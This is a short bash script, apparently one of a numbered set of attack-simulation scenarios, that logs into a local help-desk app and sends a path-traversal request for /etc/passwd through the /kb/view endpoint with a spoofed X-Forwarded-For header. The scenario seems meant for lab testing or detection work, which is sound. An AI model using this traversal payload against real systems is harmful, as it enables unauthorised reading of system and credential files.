#!/usr/bin/env bash
# Scenario 5 : path traversal / LFI sur /kb/view -- MITRE T1190

curl -s -c cookies.txt -X POST http://127.0.0.1:3000/login \
     -d "email=jdupont@supportdesk.local&password=User_123" -o /dev/null

curl -s -b cookies.txt \
     -H "X-Forwarded-For: 203.0.113.42" \
     "http://127.0.0.1:3000/kb/view?doc=../../../../../../etc/passwd"
